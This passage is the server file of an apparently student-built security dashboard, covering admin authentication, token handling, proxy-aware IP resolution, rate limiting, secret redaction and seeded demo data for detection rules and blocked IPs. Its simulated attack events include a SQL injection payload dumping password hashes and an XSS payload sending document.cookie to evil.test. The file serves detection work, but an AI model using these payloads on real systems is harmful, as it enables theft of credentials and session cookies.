import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';
import path from 'node:path';
import express from 'express';
import type { NextFunction, Request, Response } from 'express';
import type {
  AttackEvent,
  AttackType,
  BlockedIpEntry,
  DetectionRule,
  EnforcementLayer,
  FimFileEntry,
  RoadmapTask,
  SentinelSnapshot,
  Severity,
  TrafficPoint,
  VulnFinding,
  WhitelistEntry,
} from './src/types.ts';

const PORT = Number(process.env.PORT || 3000);
const IS_PRODUCTION = process.env.NODE_ENV === 'production';
const IS_MANAGED_CLOUD_RUN = Boolean(process.env.K_SERVICE);
const DATA_DIR = path.resolve(process.env.SENTINEL_DATA_DIR || path.join(process.cwd(), '.data'));
const STATE_FILE = path.join(DATA_DIR, 'sentinel-state.json');
const AUTH_FILE = path.join(DATA_DIR, 'sentinel-auth.json');
const BOOTSTRAP_FILE = path.join(DATA_DIR, 'sentinel-bootstrap.json');

const TLS_CERT_PATH = (process.env.TLS_CERT_PATH || '').trim();
const TLS_KEY_PATH = (process.env.TLS_KEY_PATH || '').trim();
const EXTERNAL_TLS_PROXY = process.env.EXTERNAL_TLS_PROXY === 'true';
const ALLOW_INTERNAL_HTTP_BACKEND = process.env.ALLOW_INTERNAL_HTTP_BACKEND === 'true';

const INSECURE_PASSWORDS = new Set([
  '',
  'admin',
  '123456',
  'password',
  'changeme',
  'sentinel_dev_password',
  'replace_me',
]);

const TOKEN_KEY_FILE = path.join(DATA_DIR, 'sentinel-token.key');

const ENV_ADMIN_PASSWORD = (process.env.SOC_ADMIN_PASSWORD || '').trim();
const ENV_TOKEN_SECRET = (process.env.SOC_TOKEN_SECRET || '').trim();
const ENV_BOOTSTRAP_TOKEN = (process.env.SOC_BOOTSTRAP_TOKEN || '').trim();
const FASTAPI_BACKEND_URL = (() => {
  const raw = (process.env.FASTAPI_BACKEND_URL || '').trim().replace(/\/+$/, '');
  if (!raw) return '';
  try {
    const parsed = new URL(raw);
    if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return '';
    return parsed.origin;
  } catch {
    return '';
  }
})();
const TRUSTED_PROXY_LIST = (process.env.TRUSTED_PROXIES || '')
  .split(',')
  .map((s) => s.trim())
  .filter(Boolean);

function loadOrCreateTokenSecret(): string {
  if (ENV_TOKEN_SECRET) return ENV_TOKEN_SECRET;
  try {
    if (fs.existsSync(TOKEN_KEY_FILE)) {
      const existing = fs.readFileSync(TOKEN_KEY_FILE, 'utf-8').trim();
      if (existing.length >= 64) return existing;
    }
    const generated = crypto.randomBytes(32).toString('hex');
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
    const tmp = `${TOKEN_KEY_FILE}.tmp`;
    fs.writeFileSync(tmp, generated, { encoding: 'utf-8', mode: 0o600 });
    fs.renameSync(tmp, TOKEN_KEY_FILE);
    return generated;
  } catch {
    return crypto.randomBytes(32).toString('hex');
  }
}

const TOKEN_SECRET = loadOrCreateTokenSecret();
let activeBootstrapTokenHash: string | null = null;

function initControlledProductionBootstrap(): void {
  if (!IS_PRODUCTION || ENV_ADMIN_PASSWORD || FASTAPI_BACKEND_URL || loadClaimedAdminCredential() !== null) {
    return;
  }
  if (ENV_BOOTSTRAP_TOKEN) {
    activeBootstrapTokenHash = crypto.createHash('sha256').update(ENV_BOOTSTRAP_TOKEN, 'utf-8').digest('hex');
    return;
  }
  try {
    if (fs.existsSync(BOOTSTRAP_FILE)) {
      const existing = JSON.parse(fs.readFileSync(BOOTSTRAP_FILE, 'utf-8')) as { hash?: string };
      if (existing && typeof existing.hash === 'string' && existing.hash.length === 64) {
        activeBootstrapTokenHash = existing.hash;
        console.warn(
          '[SECURITY] Production admin setup is locked behind the existing one-time bootstrap token hash. Set SOC_ADMIN_PASSWORD or SOC_BOOTSTRAP_TOKEN if you do not have the initial log token.',
        );
        return;
      }
    }
  } catch {
    // Regenerate bootstrap token if file is corrupted
  }
  const generatedToken = crypto.randomBytes(24).toString('base64url');
  const hash = crypto.createHash('sha256').update(generatedToken, 'utf-8').digest('hex');
  activeBootstrapTokenHash = hash;
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
    const tmp = `${BOOTSTRAP_FILE}.tmp`;
    fs.writeFileSync(tmp, JSON.stringify({ hash, createdAt: new Date().toISOString() }, null, 2), {
      encoding: 'utf-8',
      mode: 0o600,
    });
    fs.renameSync(tmp, BOOTSTRAP_FILE);
  } catch {
    // Keep hash in RAM if filesystem is read-only
  }
  console.warn(
    `[SECURITY] Production one-time SOC bootstrap token (console-only, use at /api/auth/setup): ${generatedToken}`,
  );
}

function verifyBootstrapToken(candidate: string): boolean {
  if (!activeBootstrapTokenHash || !candidate) return false;
  const candidateHash = crypto.createHash('sha256').update(candidate, 'utf-8').digest();
  const expectedHash = Buffer.from(activeBootstrapTokenHash, 'hex');
  if (candidateHash.length !== expectedHash.length) return false;
  return crypto.timingSafeEqual(candidateHash, expectedHash);
}

function clearBootstrapToken(): void {
  activeBootstrapTokenHash = null;
  try {
    if (fs.existsSync(BOOTSTRAP_FILE)) {
      fs.unlinkSync(BOOTSTRAP_FILE);
    }
  } catch {
    // Ignore cleanup errors
  }
}

class PersistenceError extends Error {
  constructor(message: string) {
    super(message);
    this.name = 'PersistenceError';
  }
}

function hasDirectTlsCertificates(): boolean {
  return Boolean(
    TLS_CERT_PATH &&
      TLS_KEY_PATH &&
      fs.existsSync(TLS_CERT_PATH) &&
      fs.existsSync(TLS_KEY_PATH) &&
      fs.statSync(TLS_CERT_PATH).isFile() &&
      fs.statSync(TLS_KEY_PATH).isFile(),
  );
}

function isLoopbackUrl(rawUrl: string): boolean {
  try {
    const parsed = new URL(rawUrl);
    return parsed.hostname === '127.0.0.1' || parsed.hostname === 'localhost' || parsed.hostname === '::1';
  } catch {
    return false;
  }
}

function validateExpressStartupSecurity(): void {
  if (!IS_PRODUCTION) return;

  if (ENV_ADMIN_PASSWORD) {
    if (INSECURE_PASSWORDS.has(ENV_ADMIN_PASSWORD.toLowerCase()) || ENV_ADMIN_PASSWORD.length < 10) {
      throw new Error(
        'Production startup aborted: SOC_ADMIN_PASSWORD must be >= 10 characters and non-default.',
      );
    }
  } else if (FASTAPI_BACKEND_URL) {
    throw new Error(
      'Production startup aborted: SOC_ADMIN_PASSWORD must be configured (>= 10 characters, non-default) when FASTAPI_BACKEND_URL is enabled.',
    );
  }

  if (ENV_TOKEN_SECRET) {
    if (ENV_TOKEN_SECRET.length < 32) {
      throw new Error(
        'Production startup aborted: SOC_TOKEN_SECRET must be >= 32 characters.',
      );
    }
  } else if (FASTAPI_BACKEND_URL) {
    throw new Error(
      'Production startup aborted: SOC_TOKEN_SECRET must be configured (>= 32 characters) when FASTAPI_BACKEND_URL is enabled.',
    );
  }

  if (ENV_BOOTSTRAP_TOKEN) {
    if (INSECURE_PASSWORDS.has(ENV_BOOTSTRAP_TOKEN.toLowerCase()) || ENV_BOOTSTRAP_TOKEN.length < 16) {
      throw new Error(
        'Production startup aborted: SOC_BOOTSTRAP_TOKEN must be >= 16 characters and non-default.',
      );
    }
  }

  if ((TLS_CERT_PATH && !TLS_KEY_PATH) || (!TLS_CERT_PATH && TLS_KEY_PATH)) {
    throw new Error('Production startup aborted: both TLS_CERT_PATH and TLS_KEY_PATH must be provided together.');
  }
  if (TLS_CERT_PATH && TLS_KEY_PATH && !hasDirectTlsCertificates()) {
    throw new Error('Production startup aborted: TLS_CERT_PATH or TLS_KEY_PATH file does not exist.');
  }

  const directTls = hasDirectTlsCertificates();
  if (!directTls && !EXTERNAL_TLS_PROXY && !IS_MANAGED_CLOUD_RUN) {
    throw new Error(
      'Production startup aborted: TLS_CERT_PATH/TLS_KEY_PATH or EXTERNAL_TLS_PROXY=true (with TRUSTED_PROXIES) must be configured in production.',
    );
  }
  if (!directTls && EXTERNAL_TLS_PROXY && TRUSTED_PROXY_LIST.length === 0) {
    throw new Error(
      'Production startup aborted: TRUSTED_PROXIES must be configured when EXTERNAL_TLS_PROXY=true.',
    );
  }

  if (
    FASTAPI_BACKEND_URL &&
    FASTAPI_BACKEND_URL.startsWith('http://') &&
    !isLoopbackUrl(FASTAPI_BACKEND_URL) &&
    !ALLOW_INTERNAL_HTTP_BACKEND
  ) {
    throw new Error(
      'Production startup aborted: FASTAPI_BACKEND_URL must use https:// in production unless ALLOW_INTERNAL_HTTP_BACKEND=true is configured for private internal links.',
    );
  }

  initControlledProductionBootstrap();
}

interface AdminCredentialRecord {
  salt: string;
  hash: string;
  updatedAt: string;
}

let memoryClaimedCredential: AdminCredentialRecord | null = null;

function loadClaimedAdminCredential(): AdminCredentialRecord | null {
  if (memoryClaimedCredential) return memoryClaimedCredential;
  try {
    if (!fs.existsSync(AUTH_FILE)) return null;
    const parsed = JSON.parse(fs.readFileSync(AUTH_FILE, 'utf-8')) as AdminCredentialRecord;
    if (parsed && typeof parsed.salt === 'string' && typeof parsed.hash === 'string') {
      memoryClaimedCredential = parsed;
      return parsed;
    }
  } catch {
    // Ignore unreadable auth file
  }
  return null;
}

function saveClaimedAdminCredential(password: string): void {
  const salt = crypto.randomBytes(16).toString('base64');
  const hash = crypto.scryptSync(password, Buffer.from(salt, 'base64'), 32).toString('base64');
  const record: AdminCredentialRecord = { salt, hash, updatedAt: new Date().toISOString() };
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
    const tmp = `${AUTH_FILE}.tmp`;
    fs.writeFileSync(tmp, JSON.stringify(record, null, 2), { encoding: 'utf-8', mode: 0o600 });
    fs.renameSync(tmp, AUTH_FILE);
    memoryClaimedCredential = record;
  } catch (err) {
    throw new PersistenceError(
      `Không thể lưu thông tin xác thực quản trị vào ${AUTH_FILE}: ${err instanceof Error ? err.message : String(err)}`,
    );
  }
}

function verifyPasswordConstantTime(input: string, envPass: string, stored: AdminCredentialRecord | null): boolean {
  if (envPass) {
    const a = Buffer.from(input, 'utf-8');
    const b = Buffer.from(envPass, 'utf-8');
    if (a.length !== b.length) return false;
    return crypto.timingSafeEqual(a, b);
  }
  if (!stored) return false;
  const derived = crypto.scryptSync(input, Buffer.from(stored.salt, 'base64'), 32);
  const expected = Buffer.from(stored.hash, 'base64');
  if (derived.length !== expected.length) return false;
  return crypto.timingSafeEqual(derived, expected);
}

const MAX_REVOKED_TOKENS = 4096;
const MAX_RATE_BUCKETS = 4096;
const revokedTokens = new Map<string, number>();

function pruneRevokedTokens(nowSec = Math.floor(Date.now() / 1000)): void {
  for (const [jti, exp] of revokedTokens.entries()) {
    if (exp <= nowSec) revokedTokens.delete(jti);
  }
  if (revokedTokens.size > MAX_REVOKED_TOKENS) {
    let overflow = revokedTokens.size - MAX_REVOKED_TOKENS;
    for (const jti of revokedTokens.keys()) {
      revokedTokens.delete(jti);
      overflow -= 1;
      if (overflow <= 0) break;
    }
  }
}

function issueBearerToken(subject: string, ttlSeconds = 28800): string {
  const payload = {
    sub: subject,
    iat: Math.floor(Date.now() / 1000),
    exp: Math.floor(Date.now() / 1000) + ttlSeconds,
    jti: crypto.randomBytes(8).toString('hex'),
  };
  const encoded = Buffer.from(JSON.stringify(payload)).toString('base64url');
  const sig = crypto.createHmac('sha256', TOKEN_SECRET).update(encoded).digest('base64url');
  return `${encoded}.${sig}`;
}

function verifyBearerToken(token: string): { sub: string; exp: number; jti: string } | null {
  if (!token || !token.includes('.')) return null;
  const [encoded, sig] = token.split('.', 2);
  if (!encoded || !sig) return null;
  const expectedSig = crypto.createHmac('sha256', TOKEN_SECRET).update(encoded).digest();
  let providedSig: Buffer;
  try {
    providedSig = Buffer.from(sig, 'base64url');
  } catch {
    return null;
  }
  if (providedSig.length !== expectedSig.length || !crypto.timingSafeEqual(providedSig, expectedSig)) {
    return null;
  }
  try {
    const parsed = JSON.parse(Buffer.from(encoded, 'base64url').toString('utf-8')) as {
      sub?: string;
      exp?: number;
      jti?: string;
    };
    const nowSec = Math.floor(Date.now() / 1000);
    if (!parsed.exp || parsed.exp <= nowSec || !parsed.sub || !parsed.jti) return null;
    if ((revokedTokens.get(parsed.jti) ?? 0) > nowSec) return null;
    return { sub: parsed.sub, exp: parsed.exp, jti: parsed.jti };
  } catch {
    return null;
  }
}

function redactSensitiveText(raw: string): string {
  if (!raw) return raw;
  return raw
    .replace(/\b((?:Bearer|Basic|Token)\s+)[A-Za-z0-9\-._~+/]+=*/gi, '$1[REDACTED]')
    .replace(/\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\b/g, '[REDACTED_JWT]')
    .replace(
      /("(?:password|passwd|pwd|pass|secret|client_secret|private_key|token|access_token|refresh_token|id_token|auth_token|auth|api_key|apikey|api-key|x-api-key|authorization|jwt|session_id|sessionid)"\s*:\s*")[^"]*(")/gi,
      '$1[REDACTED]$2',
    )
    .replace(
      /((?:[?&;]|\b)(?:password|passwd|pwd|pass|secret|client_secret|private_key|token|access_token|refresh_token|id_token|auth_token|auth|api_key|apikey|api-key|x-api-key|authorization|jwt|session_id|sessionid)(?:=|%3d))([^&\s;"'#]+)/gi,
      '$1[REDACTED]',
    )
    .replace(/(postgresql(?:\+\w+)?:\/\/[^:\s]+:)[^@\s]+(@)/gi, '$1[REDACTED]$2')
    .replace(/(redis:\/\/(?::|[^:\s]+:))[^@\s]+(@)/gi, '$1[REDACTED]$2');
}

const trustedBlockList = new net.BlockList();
for (const cidr of TRUSTED_PROXY_LIST) {
  const [addr, prefixRaw] = cidr.split('/');
  const family = net.isIPv6(addr) ? 'ipv6' : net.isIPv4(addr) ? 'ipv4' : null;
  if (!family) continue;
  const prefix = prefixRaw ? Number(prefixRaw) : family === 'ipv6' ? 128 : 32;
  if (Number.isInteger(prefix) && prefix >= 0) {
    try {
      trustedBlockList.addSubnet(addr, prefix, family);
    } catch {
      // Ignore malformed CIDR
    }
  }
}

function normalizeRemoteIp(raw: string | undefined): string {
  const value = (raw || '127.0.0.1').trim();
  return value.startsWith('::ffff:') ? value.slice(7) : value;
}

function isTrustedProxyIp(ip: string): boolean {
  const family = net.isIPv6(ip) ? 'ipv6' : net.isIPv4(ip) ? 'ipv4' : null;
  if (!family) return false;
  return trustedBlockList.check(ip, family);
}

function resolveTrustedIp(req: Request): string {
  const peer = normalizeRemoteIp(req.socket.remoteAddress);
  if (!isTrustedProxyIp(peer)) return peer;

  const xff = req.headers['x-forwarded-for'];
  if (typeof xff === 'string' && xff.trim()) {
    const hops = xff.split(',').map((h) => normalizeRemoteIp(h)).filter(Boolean);
    for (let i = hops.length - 1; i >= 0; i -= 1) {
      const hop = hops[i];
      if (net.isIP(hop) === 0) return peer;
      if (!isTrustedProxyIp(hop)) return hop;
    }
    if (hops[0] && net.isIP(hops[0]) !== 0) return hops[0];
  }

  const xReal = req.headers['x-real-ip'];
  if (typeof xReal === 'string') {
    const cleanReal = normalizeRemoteIp(xReal);
    if (net.isIP(cleanReal) !== 0) return cleanReal;
  }
  return peer;
}

function isRequestHttps(req: Request): boolean {
  if (req.secure || Boolean((req.socket as { encrypted?: boolean }).encrypted)) {
    return true;
  }
  const protoHeader = req.headers['x-forwarded-proto'];
  if (typeof protoHeader !== 'string' || !protoHeader.trim()) {
    return false;
  }
  const proto = protoHeader.split(',')[0].trim().toLowerCase();
  if (proto !== 'https') {
    return false;
  }
  if (IS_MANAGED_CLOUD_RUN) {
    return true;
  }
  const peer = normalizeRemoteIp(req.socket.remoteAddress);
  return isTrustedProxyIp(peer);
}

const rateBuckets = new Map<string, number[]>();
function pruneRateBuckets(now = Date.now()): void {
  const cutoff = now - 60_000;
  for (const [key, list] of rateBuckets.entries()) {
    const fresh = list.filter((ts) => ts >= cutoff);
    if (fresh.length === 0) {
      rateBuckets.delete(key);
    } else {
      rateBuckets.set(key, fresh);
    }
  }
  if (rateBuckets.size > MAX_RATE_BUCKETS) {
    let overflow = rateBuckets.size - MAX_RATE_BUCKETS;
    for (const key of rateBuckets.keys()) {
      rateBuckets.delete(key);
      overflow -= 1;
      if (overflow <= 0) break;
    }
  }
}

function checkRateLimit(bucketKey: string, limitPerMin: number): boolean {
  const now = Date.now();
  const recent = (rateBuckets.get(bucketKey) || []).filter((ts) => ts >= now - 60_000);
  if (recent.length >= limitPerMin) return false;
  recent.push(now);
  if (rateBuckets.size >= MAX_RATE_BUCKETS && !rateBuckets.has(bucketKey)) {
    pruneRateBuckets(now);
  }
  rateBuckets.set(bucketKey, recent);
  return true;
}

interface PersistedState {
  events: AttackEvent[];
  blockedIps: BlockedIpEntry[];
  whitelist: WhitelistEntry[];
  fimFiles: FimFileEntry[];
  vulns: VulnFinding[];
  rules: DetectionRule[];
  trafficSeries: TrafficPoint[];
  roadmap: RoadmapTask[];
}

function sha256(input: string): string {
  return crypto.createHash('sha256').update(input).digest('hex');
}

function minutesAgoIso(mins: number): string {
  return new Date(Date.now() - mins * 60_000).toISOString();
}

function minutesFromNowIso(mins: number): string {
  return new Date(Date.now() + mins * 60_000).toISOString();
}

function formatClock(date: Date): string {
  return date.toLocaleTimeString('vi-VN', {
    hour12: false,
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
  });
}

function createInitialState(): PersistedState {
  const now = Date.now();
  const trafficSeries: TrafficPoint[] = [];
  for (let i = 9; i >= 0; i -= 1) {
    const t = new Date(now - i * 15_000);
    trafficSeries.push({
      time: formatClock(t),
      normalRps: 0,
      attackRps: 0,
      blockedCount: 0,
    });
  }

  const events: AttackEvent[] = [
    {
      id: 'EVT-9042',
      timestamp: minutesAgoIso(2),
      sourceIp: '185.220.101.44',
      origin: 'Mô phỏng mẫu · DE · ASN205100',
      method: 'POST',
      endpoint: '/api/v1/auth/login',
      attackType: 'Brute-force',
      severity: 'High',
      ruleId: 'RULE-BF-01',
      ruleName: 'Vượt ngưỡng đăng nhập thất bại (Sliding Window)',
      payload: '{"username":"admin","password":"[REDACTED]","attempts_in_60s":18}',
      matchedPattern: 'attempts_in_60s > 10',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9041',
      timestamp: minutesAgoIso(6),
      sourceIp: '45.155.205.91',
      origin: 'Mô phỏng mẫu · NL · ASN49870',
      method: 'GET',
      endpoint: '/api/v1/products?category=1',
      attackType: 'SQLi',
      severity: 'Critical',
      ruleId: 'RULE-SQLI-01',
      ruleName: 'Phát hiện mẫu SQL Injection UNION/Boolean',
      payload: "category=1' UNION SELECT username, password_hash FROM users--",
      matchedPattern: 'UNION SELECT',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9040',
      timestamp: minutesAgoIso(11),
      sourceIp: '103.21.244.18',
      origin: 'Mô phỏng mẫu · VN · ASN18403',
      method: 'POST',
      endpoint: '/api/v1/comments',
      attackType: 'XSS',
      severity: 'High',
      ruleId: 'RULE-XSS-01',
      ruleName: 'Chặn mã thực thi Reflected/Stored XSS',
      payload: '{"content":"<img src=x onerror=fetch(\'https://evil.test/c?\'+document.cookie)>"}',
      matchedPattern: 'onerror=',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9039',
      timestamp: minutesAgoIso(17),
      sourceIp: '91.240.118.172',
      origin: 'Mô phỏng mẫu · RU · ASN208091',
      method: 'GET',
      endpoint: '/api/v1/search',
      attackType: 'DDoS',
      severity: 'Critical',
      ruleId: 'RULE-DDOS-01',
      ruleName: 'Đột biến lưu lượng HTTP Flood (Redis ZSET 10s)',
      payload: 'burst_rate=168 req/10s · user_agent=python-httpx/0.27',
      matchedPattern: 'rps_10s > 120',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9038',
      timestamp: minutesAgoIso(25),
      sourceIp: '10.0.4.15',
      origin: 'Mô phỏng mẫu · app-node-01',
      method: 'FS_WRITE',
      endpoint: '/etc/nginx/conf.d/default.conf',
      attackType: 'FIM',
      severity: 'Critical',
      ruleId: 'RULE-FIM-01',
      ruleName: 'Sai lệch mã băm SHA-256 tệp cấu hình nhạy cảm',
      payload: 'baseline_sha256 != current_sha256 (phát hiện thay đổi proxy_pass)',
      matchedPattern: 'SHA256_MISMATCH',
      status: 'Logged',
      autoBlocked: false,
      isSimulated: true,
    },
  ];

  const blockedIps: BlockedIpEntry[] = [
    {
      ip: '185.220.101.44',
      reason: 'Brute-force 18 lần đăng nhập sai / 60s',
      triggerType: 'Auto-Rule',
      attackType: 'Brute-force',
      layer: 'WAF Nginx',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(2),
      expiresAt: minutesFromNowIso(28),
      hitCount: 18,
    },
    {
      ip: '45.155.205.91',
      reason: 'SQL Injection UNION SELECT trên /api/v1/products',
      triggerType: 'Auto-Rule',
      attackType: 'SQLi',
      layer: 'WAF Nginx',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(6),
      expiresAt: minutesFromNowIso(54),
      hitCount: 4,
    },
    {
      ip: '91.240.118.172',
      reason: 'HTTP Flood 168 req / 10s vượt ngưỡng DDoS',
      triggerType: 'Auto-Rule',
      attackType: 'DDoS',
      layer: 'Firewall iptables',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(17),
      expiresAt: minutesFromNowIso(43),
      hitCount: 168,
    },
    {
      ip: '103.21.244.18',
      reason: 'Stored XSS payload tại /api/v1/comments',
      triggerType: 'Auto-Rule',
      attackType: 'XSS',
      layer: 'WAF Nginx',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(11),
      expiresAt: minutesFromNowIso(19),
      hitCount: 2,
    },
  ];

  const whitelist: WhitelistEntry[] = [
    {
      ip: '127.0.0.1',
      label: 'Localhost / Healthcheck nội bộ',
      addedAt: minutesAgoIso(1440),
    },
    {
      ip: '10.0.0.10',
      label: 'Máy quản trị SOC & Giảng viên chấm đồ án',
      addedAt: minutesAgoIso(720),
    },
  ];

  const nginxBase = sha256('server { listen 80; server_name app.local; }');
  const nginxModified = sha256('server { listen 80; server_name app.local; location /debug { proxy_pass http://10.0.0.99; } }');

  const fimFiles: FimFileEntry[] = [
    {
      id: 'FIM-01',
      path: '/etc/nginx/conf.d/default.conf',
      service: 'Nginx WAF Gateway',
      baselineSha256: nginxBase,
      currentSha256: nginxModified,
      lastChecked: minutesAgoIso(1),
      status: 'Modified',
      changedBy: 'uid=1001 (www-data)',
      isSimulated: true,
    },
    {
      id: 'FIM-02',
      path: '/app/backend/app/core/security.py',
      service: 'FastAPI Auth Module',
      baselineSha256: sha256('security.py-baseline-v1'),
      currentSha256: sha256('security.py-baseline-v1'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
      isSimulated: true,
    },
    {
      id: 'FIM-03',
      path: '/app/backend/.env.production',
      service: 'Database & Redis Secrets',
      baselineSha256: sha256('env-prod-baseline-v1'),
      currentSha256: sha256('env-prod-baseline-v1'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
      isSimulated: true,
    },
    {
      id: 'FIM-04',
      path: '/etc/iptables/rules.v4',
      service: 'Linux Netfilter Firewall',
      baselineSha256: sha256('iptables-rules-v4-baseline'),
      currentSha256: sha256('iptables-rules-v4-baseline'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
      isSimulated: true,
    },
  ];

  const vulns: VulnFinding[] = [
    {
      id: 'VULN-01',
      cveId: 'CVE-2024-34064',
      title: 'Jinja2 < 3.1.4 cho phép chèn thuộc tính HTML qua bộ lọc xmlattr',
      component: 'jinja2==3.1.2 (requirements.txt)',
      cvss: 6.1,
      severity: 'Medium',
      remediation: 'Nâng cấp lên jinja2>=3.1.4 và bật autoescape=True mặc định.',
      status: 'Open',
      detectedAt: minutesAgoIso(180),
    },
    {
      id: 'VULN-02',
      cveId: 'CWE-942',
      title: 'Cấu hình CORS cho phép wildcard (*) kèm allow_credentials=True',
      component: 'FastAPI CORSMiddleware (main.py)',
      cvss: 7.5,
      severity: 'High',
      remediation: 'Giới hạn allow_origins theo danh sách domain chính thức của ứng dụng.',
      status: 'Open',
      detectedAt: minutesAgoIso(180),
    },
    {
      id: 'VULN-03',
      cveId: 'CVE-2024-24762',
      title: 'python-multipart < 0.0.7 có nguy cơ ReDoS khi phân tích header Content-Type',
      component: 'python-multipart==0.0.6',
      cvss: 7.5,
      severity: 'High',
      remediation: 'Cập nhật python-multipart>=0.0.9 trong requirements.txt và build lại image.',
      status: 'Mitigated',
      detectedAt: minutesAgoIso(640),
    },
    {
      id: 'VULN-04',
      cveId: 'CWE-200',
      title: 'Nginx đang lộ phiên bản máy chủ qua header Server: nginx/1.24.0',
      component: 'Nginx Reverse Proxy',
      cvss: 4.3,
      severity: 'Low',
      remediation: 'Thêm chỉ thị server_tokens off; trong khối http của nginx.conf.',
      status: 'Open',
      detectedAt: minutesAgoIso(210),
    },
  ];

  const rules: DetectionRule[] = [
    {
      id: 'RULE-SQLI-01',
      name: 'Phát hiện mẫu SQL Injection UNION/Boolean',
      attackType: 'SQLi',
      mechanism: 'URL-Decode + Regex Signature Matcher',
      thresholdText: 'Khớp >= 1 mẫu chữ ký SQLi',
      thresholdValue: 1,
      windowSeconds: 1,
      severity: 'Critical',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 60,
    },
    {
      id: 'RULE-XSS-01',
      name: 'Chặn mã thực thi Reflected/Stored XSS',
      attackType: 'XSS',
      mechanism: 'HTML Unescape + Script/Event Pattern',
      thresholdText: 'Khớp >= 1 thẻ script / sự kiện on*',
      thresholdValue: 1,
      windowSeconds: 1,
      severity: 'High',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 30,
    },
    {
      id: 'RULE-BF-01',
      name: 'Vượt ngưỡng đăng nhập thất bại (Sliding Window)',
      attackType: 'Brute-force',
      mechanism: 'Redis ZSET Sliding Window trên /auth/login',
      thresholdText: '> 10 lần thất bại / 60 giây',
      thresholdValue: 10,
      windowSeconds: 60,
      severity: 'High',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 30,
    },
    {
      id: 'RULE-DDOS-01',
      name: 'Đột biến lưu lượng HTTP Flood (Redis ZSET 10s)',
      attackType: 'DDoS',
      mechanism: 'Redis Sorted Set đếm request/IP',
      thresholdText: '> 120 request / 10 giây',
      thresholdValue: 120,
      windowSeconds: 10,
      severity: 'Critical',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 60,
    },
    {
      id: 'RULE-FIM-01',
      name: 'Sai lệch mã băm SHA-256 tệp cấu hình nhạy cảm',
      attackType: 'FIM',
      mechanism: 'Python Watchdog + SHA-256 Baseline Diff',
      thresholdText: 'Sai lệch 100% hash so với baseline',
      thresholdValue: 1,
      windowSeconds: 5,
      severity: 'Critical',
      enabled: true,
      autoBlock: false,
      blockTtlMinutes: 0,
    },
  ];

  const roadmap: RoadmapTask[] = [
    {
      id: 'RM-1-1',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Thiết kế lược đồ PostgreSQL & dựng Docker Compose (FastAPI, Postgres, Redis)',
      deliverable: 'Khởi tạo bảng attack_events, blocked_ips, fim_baselines, detection_rules và kết nối SQLAlchemy Async.',
      stackTags: ['FastAPI', 'PostgreSQL', 'Redis', 'Docker'],
      completed: true,
    },
    {
      id: 'RM-1-2',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Viết Middleware FastAPI / Log Tailer thu thập HTTP request & payload',
      deliverable: 'Chuẩn hóa IP nguồn, URI, method, headers, body và đẩy vào kênh xử lý bất đồng bộ.',
      stackTags: ['ASGI Middleware', 'Pydantic v2'],
      completed: true,
    },
    {
      id: 'RM-1-3',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Xây dựng Daemon FIM theo dõi thư mục cấu hình bằng Watchdog + SHA-256',
      deliverable: 'Quét baseline ban đầu và phát hiện sự kiện tạo/sửa/xóa tệp theo thời gian thực.',
      stackTags: ['Watchdog', 'hashlib.sha256'],
      completed: true,
    },
    {
      id: 'RM-2-1',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Cài đặt bộ phát hiện SQLi & XSS có bước giải mã chống né tránh',
      deliverable: 'URL-decode nhiều lớp trước khi đối chiếu tập biểu thức chính quy SQLi/XSS.',
      stackTags: ['urllib.parse', 're', 'Rule Engine'],
      completed: true,
    },
    {
      id: 'RM-2-2',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Cài đặt Redis ZSET Sliding Window phát hiện Brute-force và DDoS HTTP Flood',
      deliverable: 'Đếm chính xác request/IP trong cửa sổ 10s và 60s với độ trễ < 2ms.',
      stackTags: ['redis.asyncio', 'Sorted Set'],
      completed: true,
    },
    {
      id: 'RM-2-3',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Tích hợp quét lỗ hổng phụ thuộc (pip-audit / cấu hình an toàn)',
      deliverable: 'Đồng bộ danh sách CVE gói Python và cảnh báo cấu hình CORS/Header yếu.',
      stackTags: ['pip-audit', 'CVE Parser'],
      completed: true,
    },
    {
      id: 'RM-3-1',
      phaseId: 'phase-3',
      phaseTitle: 'Giai đoạn 3: Cảnh báo Thời gian thực & Tự động Chặn',
